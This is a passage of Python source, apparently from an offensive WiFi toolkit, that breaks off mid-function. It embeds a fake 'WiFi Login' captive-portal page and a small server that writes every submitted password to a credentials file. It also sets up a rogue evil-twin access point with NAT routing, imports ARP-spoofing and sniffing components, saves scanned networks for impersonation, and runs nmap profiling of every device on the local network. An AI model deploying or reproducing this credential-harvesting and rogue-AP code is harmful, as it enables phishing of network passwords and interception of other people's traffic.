import glob
import json
import os
import re
import select
import sys
import time

from ..ui import render, menu
from ..ui.colors import *
from ..ui.keys import raw_mode
from ..core.run import run, have
from ..core.errors import XiishError, ToolMissing
from ..core import platform

from . import submenu

from ..data.site_names import display as site_display, lookup as site_lookup_any
from .sniff import (ArpMirage, Sniffer, TrafficStore,
                    classify_device, compose_os)
try:
    from .sniff import _SCAPY as SCAPY_OK
except ImportError:
    SCAPY_OK = False

PORTAL_PAGE = """<!doctype html><html><head><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1">
<title>WiFi Login</title><style>
body{font-family:sans-serif;background:#222;color:#eee;display:flex;min-height:100vh;
align-items:center;justify-content:center;margin:0}
.card{background:#333;padding:28px;border-radius:10px;text-align:center;width:320px}
input{width:100%;padding:10px;margin:8px 0;font-size:16px;border:0;border-radius:6px}
button{width:100%;padding:12px;background:#2a9;border:0;border-radius:6px;color:#fff;font-size:16px}
</style></head><body><div class=card>
<h2>WiFi Login</h2><p>Enter the password to continue</p>
<form method=post action=/><input type=password name=password placeholder="Password"
autocomplete=off><button>Connect</button></form></div></body></html>"""

PORTAL_SERVER = """#!/usr/bin/env python3
import http.server, sys
from datetime import datetime
creds = sys.argv[1]
page = open(sys.argv[2], encoding="utf-8").read() if len(sys.argv) > 2 else ""

class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(page.encode())

    def do_POST(self):
        ln = int(self.headers.get("Content-Length", 0) or 0)
        data = self.rfile.read(ln).decode("utf-8", "replace")
        with open(creds, "a", encoding="utf-8") as f:
            f.write(datetime.now().strftime("%Y-%m-%d %H:%M:%S") + "  " + data + "\\n")
        self.send_response(302)
        self.send_header("Location", "/")
        self.end_headers()

http.server.ThreadingHTTPServer(("0.0.0.0", 80), H).serve_forever()
"""

_FREQ_CH = {2412: 1, 2417: 2, 2422: 3, 2427: 4, 2432: 5, 2437: 6, 2442: 7,
            2447: 8, 2452: 9, 2457: 10, 2462: 11, 2467: 12, 2472: 13}


def _ts():
    return time.strftime("%Y%m%d-%H%M%S")


def _ifaces():
    r = run("iw dev 2>/dev/null")
    names = [l.split()[1] for l in r.out.splitlines() if l.strip().startswith("Interface")]
    if not names:
        names = platform.wireless_ifaces()
    if len(names) < 2:
        return names
    assoc = []
    for n in names:
        lk = run(f"iw dev {n} link 2>/dev/null")
        if "Connected to" in lk.out:
            assoc.append(n)
    return assoc + [n for n in names if n not in assoc]


def _first_phy():
    r = run("iw dev 2>/dev/null")
    ifaces = [l.split()[1] for l in r.out.splitlines() if l.strip().startswith("Interface")]
    if len(ifaces) > 1:
        ordered = _ifaces()
        if ordered:
            ifaces = ordered
    phy = next((l.strip().split()[0].replace("#", "")
                for l in r.out.splitlines() if l.strip().startswith("phy#")), "phy0")
    fallback = platform.default_iface() or "wlan0"
    return (ifaces[0] if ifaces else fallback), phy


def _mon_iface():
    """Return an interface currently in monitor mode, or None."""
    r = run("iw dev 2>/dev/null")
    names = [l.split()[1] for l in r.out.splitlines() if l.strip().startswith("Interface")]
    for n in names:
        t = run(f"iw dev {n} info 2>/dev/null | grep -oE 'type [a-z0-9]+' || true")
        if "monitor" in t.out:
            return n
    return None


def _mon_capable():
    """Any interface currently in monitor mode, or a phy advertising it."""
    if _mon_iface():
        return True
    r = run("iw phy 2>/dev/null | grep -B8 -E '^\\s+monitor$' | head -20 || true")
    return bool(r.out.strip())


def _profiles_dir():
    d = os.path.join(os.path.expanduser("~"), ".xiish", "wifi-profiles")
    try:
        os.makedirs(d, exist_ok=True)
    except OSError:
        pass
    return d


def _profile_names():
    return sorted(os.path.splitext(os.path.basename(f))[0]
                  for f in glob.glob(os.path.join(_profiles_dir(), "*.conf")))


def _wpa_conf(ssid, psk, hidden):
    lines = [f'ssid="{ssid}"', f"psk={psk}", "key_mgmt=WPA-PSK"]
    if hidden:
        lines.append("scan_ssid=1")
    return "network={\n    " + "\n    ".join(lines) + "\n}\n"


def _sta_channel():
    """(channel, band) of the current STA link ('g'/'a'), or None when not connected.

    This fullmac firmware only runs STA + AP together on the SAME channel:
    hostapd on a different channel makes the AP fail (or drops the STA link),
    so every AP flow must lock to the connected network's channel.
    """
    for n in _ifaces():
        r = run(f"iw dev {n} link 2>/dev/null")
        m = re.search(r"freq:\s*(\d+)\.?\d*", r.out)
        if not m:
            continue
        freq = int(m.group(1))
        if freq > 5000:
            return max(1, (freq - 5000) // 5), "a"
        ch = _FREQ_CH.get(freq) or max(1, min(13, (freq - 2407) // 5))
        return ch, "g"
    return None


def _ap_params(default_ch="6"):
    """Channel + band to use for an AP. Locks to the STA channel when connected."""
    sta = _sta_channel()
    if sta:
        ch, band = sta
        render.note(f"WiFi link is on ch {ch} ({band}) — AP locked to the SAME channel so both stay up")
        return ch, band
    ch = menu.ask("Channel", default=str(default_ch))
    try:
        ch = int(ch or default_ch)
    except ValueError:
        ch = 6
    return ch, "a" if ch > 14 else "g"


def _ap_params_noask(default_ch="6"):
    """Non-interactive variant of _ap_params (never prompts for a channel)."""
    sta = _sta_channel()
    if sta:
        return sta[0], sta[1]
    try:
        ch = int(default_ch)
    except ValueError:
        ch = 6
    return ch, "a" if ch > 14 else "g"


def _uplink_table(iface):
    """Android policy-routing table for the STA uplink (e.g. 1018 on wlan0).

    This chroot's main table has no default route and the rule list ends in
    'from all unreachable' — forwarded AP-client packets must be steered into
    the uplink's table or they are dropped before NAT applies.
    """
    r = run(f"ip rule 2>/dev/null | grep 'iif lo oif {iface} ' | grep -oE 'lookup [0-9]+' | head -1")
    m = re.search(r"lookup (\d+)", r.out)
    return m.group(1) if m else None


def _nat_up(iface):
    run("sysctl -w net.ipv4.ip_forward=1 >/dev/null 2>&1", timeout=5)
    ok = run(f"iptables -t nat -C POSTROUTING -o {iface} -j MASQUERADE 2>/dev/null || "
             f"iptables -t nat -A POSTROUTING -o {iface} -j MASQUERADE", timeout=10).rc == 0
    # Samsung/Android tethering FORWARD chain ends in DROP; let AP traffic through.
    # Prefer oem_fwd (stable vendor chain, jumped first), then tetherctrl_FORWARD,
    # then plain FORWARD for generic Linux.
    for chain in ("oem_fwd", "tetherctrl_FORWARD", "FORWARD"):
        run(f"iptables -C {chain} -i ap0 -j ACCEPT 2>/dev/null || "
            f"iptables -I {chain} 1 -i ap0 -j ACCEPT 2>/dev/null", timeout=5)
        run(f"iptables -C {chain} -o ap0 -j ACCEPT 2>/dev/null || "
            f"iptables -I {chain} 1 -o ap0 -j ACCEPT 2>/dev/null", timeout=5)
    tbl = _uplink_table(iface)
    if tbl:
        # 9047: dnsmasq's own DHCP replies (src AP IP -> AP subnet) stay local
        run("ip rule add from 10.10.0.1 to 10.10.0.0/24 lookup main prio 9047 2>/dev/null", timeout=5)
        # 9048: limited broadcast (DHCP DISCOVER/OFFER) must stay local
        run("ip rule add to 255.255.255.255 lookup main prio 9048 2>/dev/null", timeout=5)
        # 9049: anything to/from the AP subnet stays local (DHCP replies, captive portal)
        run("ip rule add to 10.10.0.0/24 lookup main prio 9049 2>/dev/null", timeout=5)
        # 9050: client traffic forwarded FROM the AP rides the STA uplink table
        run(f"ip rule add from 10.10.0.0/24 lookup {tbl} prio 9050 2>/dev/null", timeout=5)
        # 9051: dnsmasq's own upstream queries (src = AP IP) use the STA uplink too
        run(f"ip rule add from 10.10.0.1 lookup {tbl} prio 9051 2>/dev/null", timeout=5)
        render.note(f"AP clients routed via uplink policy table {tbl} (Android routing fix)")
    else:
        render.warn("  could not find the uplink policy table — clients may not reach the internet")
    box = run("ip route get 10.10.0.5 from 10.10.0.1 2>&1 | head -1")
    if "dev ap0" not in box.out:
        render.warn("  DHCP reply path could not reach ap0 — clients won't get an address")
    else:
        render.note("DHCP + return-path rules live (to 10.10.0.0/24 -> main)")
    return ok


def _nat_down(iface):
    run(f"iptables -t nat -D POSTROUTING -o {iface} -j MASQUERADE 2>/dev/null", timeout=5)
    for chain in ("oem_fwd", "tetherctrl_FORWARD", "FORWARD"):
        run(f"iptables -D {chain} -i ap0 -j ACCEPT 2>/dev/null", timeout=5)
        run(f"iptables -D {chain} -o ap0 -j ACCEPT 2>/dev/null", timeout=5)
    run("ip rule del from 10.10.0.1 to 10.10.0.0/24 prio 9047 2>/dev/null", timeout=5)
    run("ip rule del to 255.255.255.255 prio 9048 2>/dev/null", timeout=5)
    run("ip rule del to 10.10.0.0/24 prio 9049 2>/dev/null", timeout=5)
    run("ip rule del from 10.10.0.0/24 prio 9050 2>/dev/null", timeout=5)
    run("ip rule del from 10.10.0.1 prio 9051 2>/dev/null", timeout=5)


def _scan_state():
    return os.path.join(os.path.expanduser("~"), ".xiish", "wifi-scan-last.json")


def _save_scan(rows):
    try:
        os.makedirs(os.path.dirname(_scan_state()), exist_ok=True)
        with open(_scan_state(), "w") as f:
            json.dump(rows, f)
    except Exception:
        pass


def _load_scan():
    try:
        with open(_scan_state()) as f:
            return json.load(f)
    except Exception:
        return []


_MAC_RE = re.compile(r"^([0-9a-f]{2}:){5}[0-9a-f]{2}$", re.I)


def _ch(freq):
    try:
        return _FREQ_CH.get(int(freq), "?")
    except (TypeError, ValueError):
        return "?"


def _scan_networks(iface):
    r = run(f"iw dev {iface} scan 2>&1", timeout=40)
    rows = []
    cur = {}
    for line in r.out.splitlines():
        line = line.strip()
        if line.startswith("BSS "):
            mac = line.split()[1].split("(")[0].strip()
            if cur:
                rows.append(cur)
            if not _MAC_RE.match(mac):
                cur = {}
                continue
            cur = {"bssid": mac, "ssid": "?", "freq": "?",
                   "signal": "?", "security": "OPEN"}
        elif line.startswith("SSID:"):
            if cur:
                cur["ssid"] = line.split(":", 1)[1].strip() or "(hidden)"
        elif line.startswith("freq:"):
            if cur:
                cur["freq"] = line.split()[1]
        elif line.startswith("signal:"):
            if cur:
                cur["signal"] = line.split()[1]
        elif line.startswith("RSN:"):
            if cur:
                cur["security"] = "WPA2"
        elif line.startswith("WPA:"):
            if cur:
                cur["security"] = "WPA"
    if cur:
        rows.append(cur)
    return rows


def _subnet():
    r = run("ip -4 -br addr 2>/dev/null")
    wifi_cidr = None
    other_cidr = None
    for line in r.out.splitlines():
        parts = line.split()
        if len(parts) < 3 or parts[0] == "lo":
            continue
        if parts[1] == "DOWN":
            continue
        cidr = parts[2]
        if cidr.startswith("169.254."):
            continue
        iface = parts[0]
        # Prefer wireless interfaces (wlan*, wifi*, phy*)
        if iface.startswith("wlan") or iface.startswith("wifi") or iface.startswith("phy"):
            if wifi_cidr is None:
                wifi_cidr = cidr
        elif other_cidr is None:
            other_cidr = cidr
    return wifi_cidr or other_cidr or ""


def _netinfo():
    r = run("ip -4 -br addr 2>/dev/null")
    nets = []
    for line in r.out.splitlines():
        parts = line.split()
        if len(parts) < 3 or parts[0] == "lo":
            continue
        if parts[1] == "DOWN":
            continue
        cidr = parts[2]
        if cidr.startswith("169.254."):
            continue
        nets.append((parts[0], cidr))
    return nets


def _my_ip(iface):
    r = run(f"ip -4 addr show {iface} 2>/dev/null | grep -oE 'inet [0-9.]+' | head -1")
    return r.out.strip().split()[1] if r.out.strip() else ""


def _gateway(subnet):
    r = run("ip route show table all 2>/dev/null | grep -m1 'default via'")
    m = re.search(r"default via ([\d.]+)", r.out)
    if m:
        return m.group(1)
    try:
        import ipaddress
        net = ipaddress.ip_network(subnet, strict=False)
        return str(net.network_address + 1)
    except ValueError:
        return ""


def _nmap_sn(app, subnet):
    hosts = []
    cur = None
    run("pkill -x nmap 2>/dev/null", timeout=5)
    r = run(f"nmap -sn -T4 --max-retries 2 {subnet} 2>/dev/null", timeout=app.config.get("timeout", 120), cap=False)
    for line in r.out.splitlines():
        line = line.strip()
        m = re.match(r"Nmap scan report for (.+)", line)
        if m:
            ip = m.group(1)
            host = "?"
            mm = re.match(r"(.+?) \\(([0-9.]+)\\)$", ip)
            if mm:
                host, ip = mm.group(1), mm.group(2)
            cur = {"ip": ip, "host": host, "mac": "?", "vendor": "?"}
            hosts.append(cur)
        elif line.startswith("MAC Address:"):
            if cur:
                rest = line[len("MAC Address:"):].strip()
                if "(" in rest:
                    mac, vendor = rest.split("(", 1)
                    cur["mac"] = mac.strip()
                    cur["vendor"] = vendor.rstrip(")")
                else:
                    cur["mac"] = rest
    return hosts


def _ap_up(iface, phyid, hostapd_c, dnsmasq_c, ipnet="10.10.0.1/24"):
    exists = run("iw dev ap0 info 2>/dev/null", timeout=5).rc == 0
    if not exists:
        r = run(f"iw phy {phyid} interface add ap0 type __ap 2>&1", timeout=10)
        if r.rc != 0:
            render.warn(f"  could not create ap0: {r.out.strip() or r.err.strip()}")
            render.note("  try manually: iw phy " + phyid + " interface add ap0 type __ap")
            return False
    else:
        render.note("  reusing existing ap0 interface")
    run(f"ip addr flush dev ap0 2>/dev/null", timeout=5)
    run(f"ip addr add {ipnet} dev ap0", timeout=10)
    run("ip link set ap0 up", timeout=5)
    run("pkill -f 'dnsmasq --conf-file' 2>/dev/null; pkill hostapd 2>/dev/null", timeout=5)
    if dnsmasq_c:
        run(f"dnsmasq --conf-file={dnsmasq_c} --no-resolv --no-daemon >/dev/null 2>&1 &",
            timeout=5, detach=True)
    return True


def _ap_down():
    run("pkill -f 'dnsmasq --conf-file' 2>/dev/null", timeout=5)
    run("pkill hostapd 2>/dev/null", timeout=5)
    run("iw dev ap0 del 2>/dev/null", timeout=5)


def status(app):
    if not have("iw"):
        render.warn("  iw not found — install with: apt install iw")
        render.pause()
        return
    r = run("iw dev")
    render.panel("iw dev", r.out.strip() or "(no wireless interfaces)")
    r = run("iw phy 2>/dev/null | grep -E '^\\tSupported interface modes|^\\t\\t' | head -30")
    render.panel("Supported interface modes", r.out.strip() or "(no phy)")
    r = run("iw reg get 2>/dev/null | head -6")
    render.panel("Regulatory", r.out.strip() or "")
    ifaces = _ifaces()
    if ifaces:
        iface = ifaces[0]
        pairs = []
        r = run(f"iw dev {iface} link 2>/dev/null")
        for line in r.out.splitlines():
            line = line.strip()
            if ":" in line and not line.startswith("Connected to"):
                k, v = line.split(":", 1)
                pairs.append((k.strip(), v.strip()[:60]))
        r = run("ip route 2>/dev/null | grep default | awk '{print $3}' | head -1")
        pairs.append(("gateway", r.out.strip() or "none"))
        r = run(f"ip -s link show {iface} 2>/dev/null | grep -A1 '^\\s*RX' | tail -2")
        pairs.append(("traffic", r.out.strip().replace("  ", " ") or "?"))
        render.kv(f"Link — {iface}", pairs)
    render.pause()


def mon_cap(app):
    r = run("iw phy 2>/dev/null | grep -c 'monitor'")
    has_mon = r.out.strip() != "0"
    render.marker_ok("phy advertises monitor mode") if has_mon else render.marker_warn("phy does NOT advertise monitor mode")
    r = run("iw dev 2>/dev/null")
    phy = next((l.strip().split()[0].replace("#", "")
                for l in r.out.splitlines() if l.strip().startswith("phy#")), "phy0")
    ifaces = [l.split()[1] for l in r.out.splitlines() if l.strip().startswith("Interface")]
    if ifaces:
        r = run(f"iw phy {phy} interface add mon0 type monitor 2>&1")
        r2 = run("iw dev mon0 info 2>&1", timeout=5)
        if r2.rc == 0:
            render.marker_ok(f"mon0 created on {ifaces[0]} — monitor mode WORKING")
            run("iw dev mon0 del")
            return render.pause()
        render.warn("  driver refused monitor interface (fullmac firmware wall on this device)")
    render.note("On fullmac (Samsung/Broadcom) radios monitor mode is impossible at firmware level.")
    render.note("Available: handshake capture (managed), evil twin AP, wifite reaver pwn (if targets allow)")
    render.pause()


def scan(app):
    if not have("iw"):
        raise ToolMissing("iw", "apt install iw")
    ifaces = _ifaces()
    if not ifaces:
        render.warn("  no wireless interfaces found")
        render.pause()
        return
    iface = ifaces[0]
    render.note(f"scanning with {orange(iface)} (30s)")
    rows = _scan_networks(iface)
    if not rows:
        render.warn("  no networks found (interface may be off or scanning denied)")
        render.pause()
        return
    rrows = sorted(rows, key=lambda x: x.get("signal", "?"), reverse=True)
    table_rows = []
    for x in rrows[:25]:
        sig_s = x.get("signal", "?")
        try:
            sig = int(float(str(sig_s).split()[0]))
        except (ValueError, TypeError):
            sig = -999
        if sig > -67:
            c = ok(f"{sig} dBm")
        elif sig > -80:
            c = warn(f"{sig} dBm")
        else:
            c = gray(f"{sig} dBm")
        table_rows.append((x["bssid"], x["ssid"][:24], _ch(x["freq"]),
                           x.get("security", "OPEN"), c))
    render.table(["BSSID", "SSID", "ch", "sec", "signal"], table_rows)
    render.marker_ok(f"{len(rows)} networks seen — saved for clone/impersonate")
    _save_scan(rrows)
    try:
        os.makedirs(app.config.sessions_dir(), exist_ok=True)
        csv = os.path.join(app.config.sessions_dir(), f"wifi-scan-{_ts()}.csv")
        with open(csv, "w") as f:
            f.write("bssid,ssid,channel,security,freq,signal\n")
            for x in rrows:
                f.write(f"{x['bssid']},{x['ssid']},{_ch(x['freq'])},"
                        f"{x.get('security', 'OPEN')},{x['freq']},{x.get('signal', '?')}\n")
        render.marker_ok(f"wardrive CSV → {orange(csv)}")
    except OSError:
        pass
    render.pause()


def _deep_scan_host(ip, mac, vendor, hostname, timeout=60):
    """Deep scan a single host for OS, services, hostname, etc."""
    results = {
        "ip": ip,
        "mac": mac,
        "vendor": vendor,
        "hostname": hostname,
        "os": "?",
        "ports": [],
        "rdns": "?",
        "netbios": "?",
        "smb_os": "?",
        "mdns": "?",
        "http_title": "?",
        "ssl_cert": "?",
    }
    
    # Quick service scan
    rr = run(f"nmap -T4 -F -sV --version-intensity 2 {ip} -oN - 2>/dev/null", timeout=timeout, cap=False)
    for line in rr.out.splitlines():
        line = line.strip()
        m = re.match(r"^(\d+)/(tcp|udp)\s+(open|filtered)\s+(\S+)(?:\s+(.*))?", line)
        if m:
            port, proto, state, service, extra = m.groups()
            results["ports"].append((f"{port}/{proto}", state, service, extra or ""))
        if "OS details:" in line:
            results["os"] = line.replace("OS details:", "").strip()
        elif "Running:" in line:
            results["os"] = line.replace("Running:", "").strip()

    # Reverse DNS
    rr = run(f"getent hosts {ip} 2>/dev/null", timeout=5)
    if rr.out.strip() and rr.out.strip() != ip:
        results["rdns"] = rr.out.strip().split()[0]

    # NetBIOS
    rr = run(f"nbtscan -r {ip} 2>/dev/null", timeout=10)
    if rr.out.strip():
        for line in rr.out.splitlines():
            if ip in line and not line.startswith("IP address"):
                parts = line.split()
                if len(parts) >= 2:
                    results["netbios"] = parts[1]
                    break

    # SMB OS discovery
    rr = run(f"nmap -T4 -p 445 --script smb-os-discovery {ip} -oN - 2>/dev/null", timeout=30, cap=False)
    for line in rr.out.splitlines():
        if "OS:" in line:
            results["smb_os"] = line.split("OS:")[-1].strip()
            break

    # mDNS
    rr = run(f"nmap -T4 -p 5353 --script dns-service-discovery {ip} -oN - 2>/dev/null", timeout=15, cap=False)
    if rr.out.strip() and "open" in rr.out:
        for line in rr.out.splitlines():
            if "service" in line.lower() or "name" in line.lower():
                results["mdns"] = line.strip()[:40]
                break

    # HTTP title + SSL cert
    rr = run(f"nmap -T4 -p 80,443 --script http-title,ssl-cert {ip} -oN - 2>/dev/null", timeout=30, cap=False)
    for line in rr.out.splitlines():
        if "http-title:" in line:
            results["http_title"] = line.split("http-title:")[-1].strip()[:40]
        if "Subject:" in line and "commonName=" in line:
            cn = re.search(r"commonName=([^/,\s]+)", line)
            if cn:
                results["ssl_cert"] = cn.group(1)[:40]

    return results


def connected_devices(app):
    if not have("nmap"):
        raise ToolMissing("nmap", "apt install nmap")
    subnet = _subnet()
    if not subnet:
        render.warn("  no active IPv4 subnet — connect to a network first")
        render.pause()
        return
    
    # Ask scan mode
    mode = menu.select("Scan mode", [
        ("Quick ARP only", "fast, MAC + vendor only"),
        ("Deep scan all", "OS, services, hostnames, SSL, SMB, mDNS — slower"),
    ], color=CYAN)
    if mode[0] != "select":
        return
    
    deep = (mode[1] == 1)
    
    render.note(f"ARP-scanning {orange(subnet)} ...")
    hosts = _nmap_sn(app, subnet)
    if not hosts:
        render.warn("  no hosts found (need root raw sockets / same L2)")
        render.pause()
        return
    
    rows = sorted(hosts, key=lambda h: h["ip"])
    
    if not deep:
        render.table(["IP", "hostname", "MAC", "vendor"],
                     [(h["ip"], h["host"][:16], h["mac"][:19], h["vendor"][:22]) for h in rows])
        render.marker_ok(f"{len(rows)} device(s) on {subnet}")
    else:
        render.note(f"Deep scanning {len(rows)} host(s) — this takes ~{len(rows)*20}s ...")
        deep_results = []
        for i, h in enumerate(rows):
            render.note(f"  [{i+1}/{len(rows)}] Scanning {orange(h['ip'])} ...")
            dr = _deep_scan_host(h["ip"], h["mac"], h["vendor"], h["host"])
            deep_results.append(dr)
        
        # Build comprehensive table
        table_rows = []
        for dr in deep_results:
            # Determine best hostname
            hostname = dr["hostname"]
            if hostname == "?" or hostname == dr["ip"]:
                if dr["rdns"] != "?":
                    hostname = dr["rdns"]
                elif dr["netbios"] != "?":
                    hostname = dr["netbios"]
                elif dr["mdns"] != "?":
                    hostname = dr["mdns"]
                elif dr["http_title"] != "?":
                    hostname = dr["http_title"]
            
            # Determine best OS
            os_ = dr["os"]
            if os_ == "?" and dr["smb_os"] != "?":
                os_ = dr["smb_os"]
            
            # Port summary
            open_ports = [p[0] for p in dr["ports"] if p[1] == "open"]
            ports_str = ", ".join(open_ports[:8]) + ("..." if len(open_ports) > 8 else "")
            if not ports_str:
                ports_str = "none"
            
            table_rows.append((
                dr["ip"],
                hostname[:20],
                dr["mac"][:17],
                dr["vendor"][:18],
                os_[:25],
                ports_str[:50],
                dr["ssl_cert"][:20] if dr["ssl_cert"] != "?" else "",
            ))
        
        render.table(["IP", "Hostname", "MAC", "Vendor", "OS", "Open Ports", "SSL Cert"], table_rows)
        render.marker_ok(f"{len(rows)} device(s) fully profiled on {subnet}")
    
    try:
        os.makedirs(app.config.sessions_dir(), exist_ok=True)
        out = os.path.join(app.config.sessions_dir(), f"devices-{_ts()}.csv")
        with open(out, "w") as f:
            if deep:
                f.write("ip,mac,vendor,hostname,os,open_ports,rdns,netbios,smb_os,mdns,http_title,ssl_cert\n")
                for dr in deep_results:
                    open_ports = ";".join([p[0] for p in dr["ports"] if p[1] == "open"])
                    f.write(f"{dr['ip']},{dr['mac']},{dr['vendor']},{dr['hostname']},{dr['os']},{open_ports},{dr['rdns']},{dr['netbios']},{dr['smb_os']},{dr['mdns']},{dr['http_title']},{dr['ssl_cert']}\n")
            else:
                f.write("ip,host,mac,vendor\n")
                for h in rows:
                    f.write(f"{h['ip']},{h['host']},{h['mac']},{h['vendor']}\n")
        render.marker_ok(f"saved → {orange(out)}")
    except OSError:
        pass
    render.pause()


def device_inspector(app):
    if not have("nmap"):
        raise ToolMissing("nmap", "apt install nmap")
    subnet = _subnet()
    hosts = _nmap_sn(app, subnet) if subnet else []
    if hosts:
        items = [(f"{h['ip']}  {h['host']}", f"{h['mac']} {h['vendor']}") for h in hosts]
    else:
        items = []
    if not items:
        ip = menu.ask("Target IP (scan found nothing)", default="")
        if not ip:
            return
        hosts = [{"ip": ip, "host": "?", "mac": "?", "vendor": "?"}]
        items = [(ip, "manual target")]
    res = menu.select("Inspect device", items, color=CYAN)
    if res[0] != "select":
        return
    h = hosts[res[1]]
    ip = h["ip"]
    mac = h["mac"]
    vendor = h["vendor"]
    hostname = h["host"]

    render.note(f"Deep scanning {orange(ip)} ...")

    results = {}

    rr = run(f"nmap -T4 -F -sV --version-intensity 2 {ip} -oN - 2>/dev/null", timeout=120, cap=False)
    results["quick"] = rr.out

    rr = run(f"nmap -T4 -p- --min-rate 1000 {ip} -oN - 2>/dev/null", timeout=180, cap=False)
    results["full_ports"] = rr.out

    rr = run(f"nmap -T4 -p 139,445 --script smb-os-discovery,smb-security-mode {ip} -oN - 2>/dev/null", timeout=60, cap=False)
    results["smb"] = rr.out

    rr = run(f"nmap -T4 -p 5353 --script dns-service-discovery {ip} -oN - 2>/dev/null", timeout=30, cap=False)
    results["mdns"] = rr.out

    rr = run(f"nmap -T4 -p 1900 --script upnp-info {ip} -oN - 2>/dev/null", timeout=30, cap=False)
    results["upnp"] = rr.out

    rr = run(f"nmap -T4 --script http-title,http-server-header,ssl-cert {ip} -oN - 2>/dev/null", timeout=60, cap=False)
    results["scripts"] = rr.out

    rr = run(f"getent hosts {ip} 2>/dev/null", timeout=5)
    results["rdns"] = rr.out.strip()

    rr = run(f"nbtscan -r {ip} 2>/dev/null", timeout=10)
    results["netbios"] = rr.out.strip()

    all_ports = []
    for key, out in results.items():
        for line in out.splitlines():
            line = line.strip()
            m = re.match(r"^(\d+)/(tcp|udp)\s+(open|filtered)\s+(\S+)(?:\s+(.*))?", line)
            if m:
                port, proto, state, service, extra = m.groups()
                all_ports.append((f"{port}/{proto}", state, service, extra or ""))

    seen = set()
    uniq_ports = []
    for p in all_ports:
        if p[0] not in seen:
            seen.add(p[0])
            uniq_ports.append(p)

    if uniq_ports:
        render.table(["port", "state", "service", "version"], [(p[0], p[1], p[2], p[3][:40]) for p in uniq_ports])
    else:
        render.warn("  no open ports found")

    if results["rdns"] and results["rdns"] != ip:
        render.marker_ok(f"Reverse DNS: {results['rdns']}")
    if results["netbios"]:
        render.panel("NetBIOS", results["netbios"])
    if "smb" in results and results["smb"].strip():
        for line in results["smb"].splitlines():
            if "OS:" in line or "Computer name:" in line or "Domain:" in line or "Workgroup:" in line:
                render.marker_ok(f"SMB: {line.strip()}")
    if "mdns" in results and results["mdns"].strip():
        render.panel("mDNS/Bonjour", results["mdns"][:500])
    if "upnp" in results and results["upnp"].strip():
        render.panel("UPnP", results["upnp"][:500])

    try:
        os.makedirs(app.config.sessions_dir(), exist_ok=True)
        report = os.path.join(app.config.sessions_dir(), f"device-{ip.replace('.', '-')}-{_ts()}.md")
        with open(report, "w") as f:
            f.write(f"# Device Deep Inspection Report\n\n")
            f.write(f"- **IP**: {ip}\n")
            f.write(f"- **MAC**: {mac}\n")
            f.write(f"- **Vendor**: {vendor}\n")
            f.write(f"- **Hostname (ARP)**: {hostname}\n")
            f.write(f"- **Reverse DNS**: {results['rdns'] or 'none'}\n\n")
            f.write(f"## Open Ports\n\n")
            if uniq_ports:
                f.write("| Port | State | Service | Version |\n|------|-------|---------|---------|\n")
                for p in uniq_ports:
                    f.write(f"| {p[0]} | {p[1]} | {p[2]} | {p[3]} |\n")
            else:
                f.write("None found\n")
            f.write(f"\n## Reverse DNS\n\n```\n{results['rdns'] or 'none'}\n```\n")
            f.write(f"\n## NetBIOS\n\n```\n{results['netbios'] or 'None'}\n```\n")
            f.write(f"\n## SMB\n\n```\n{results['smb'][:2000] or 'None'}\n```\n")
            f.write(f"\n## mDNS\n\n```\n{results['mdns'][:2000] or 'None'}\n```\n")
            f.write(f"\n## UPnP\n\n```\n{results['upnp'][:2000] or 'None'}\n```\n")
            f.write(f"\n## HTTP/SSL Scripts\n\n```\n{results['scripts'][:3000] or 'None'}\n```\n")
        render.marker_ok(f"Full report saved → {orange(report)}")
    except OSError:
        pass
    render.pause()


def live_monitor(app):
    if not have("nmap"):
        raise ToolMissing("nmap", "apt install nmap")
    subnet = _subnet()
    if not subnet:
        render.warn("  no active IPv4 subnet — connect to a network first")
        render.pause()
        return
    os.makedirs(app.config.sessions_dir(), exist_ok=True)
    logp = os.path.join(app.config.sessions_dir(), f"wifi-monitor-{_ts()}.txt")
    prev = {}
    render.note(f"live device monitor on {orange(subnet)} — log: {logp}")
    render.pause()
    with raw_mode():
        while True:
            render.clear()
            render.h1("Live connection monitor", ch="\u2500", col=OK)
            hosts = _nmap_sn(app, subnet)
            cur = {h["ip"]: h for h in hosts}
            new_ = [h for ip, h in cur.items() if ip not in prev]
            left = [ip for ip in prev if ip not in cur]
            if cur:
                render.table(["IP", "host", "MAC", "vendor"],
                             [(h["ip"], h["host"][:14], h["mac"][:17], h["vendor"][:20])
                              for h in sorted(cur.values(), key=lambda x: x["ip"])])
            else:
                render.warn("  no hosts found in this pass")
            if new_:
                print(ok("  NEW:  " + ", ".join(h["ip"] for h in new_)))
            if left:
                print(dim("  GONE: " + ", ".join(left)))
            try:
                with open(logp, "a") as f:
                    now = time.strftime("%H:%M:%S")
                    for h in new_:
                        f.write(f"{now} + {h['ip']} {h['mac']} {h['vendor']}\n")
                    for ip in left:
                        f.write(f"{now} - {ip}\n")
            except OSError:
                pass
            prev = cur
            print(dim("  [q] quit  (refresh every ~10s)"))
            r, _, _ = select.select([sys.stdin], [], [], 10.0)
            if r and sys.stdin.read(1) in ("q", "Q"):
                break
    render.pause()


def net_map(app):
    nets = _netinfo()
    if not nets:
        render.warn("  no active IPv4 subnets — connect to a network first")
        render.pause()
        return
    if not have("nmap"):
        raise ToolMissing("nmap", "apt install nmap")
    render.note("mapping every active subnet (ARP-scan each range)...")
    devices = []
    rows = []
    for iface, cidr in nets:
        hosts = _nmap_sn(app, cidr)
        try:
            import ipaddress
            net = ipaddress.ip_network(cidr, strict=False)
            rng = f"{net.network_address + 1} - {net.broadcast_address - 1}"
        except (ValueError, OverflowError):
            rng = cidr
        rows.append((rng[:30], iface, f"{len(hosts)} device(s)"))
        for h in hosts:
            devices.append((h["ip"], iface, h["mac"], h["vendor"]))
    render.table(["IP range", "iface", "devices"], rows)
    if devices:
        render.table(["IP", "net", "MAC", "vendor"],
                     [(d[0], d[1], d[2][:17], d[3][:20]) for d in sorted(devices)])
    gw = run("ip route show table all 2>/dev/null | grep -m1 'default via'")
    m = re.search(r"default via ([\d.]+) dev (\S+)", gw.out)
    if m:
        render.marker_ok(f"internet gateway: {m.group(1)} via {m.group(2)}")
    else:
        render.note("no default route in this netns — Android handles routing via policy tables")
    render.pause()


def site_lookup(app):
    render.note("built-in real-name map (~100k sites: Wikidata + curated overrides)")
    from ..data.site_names import known_host_count
    render.marker_ok(f"map loaded: {known_host_count():,} domains")
    while True:
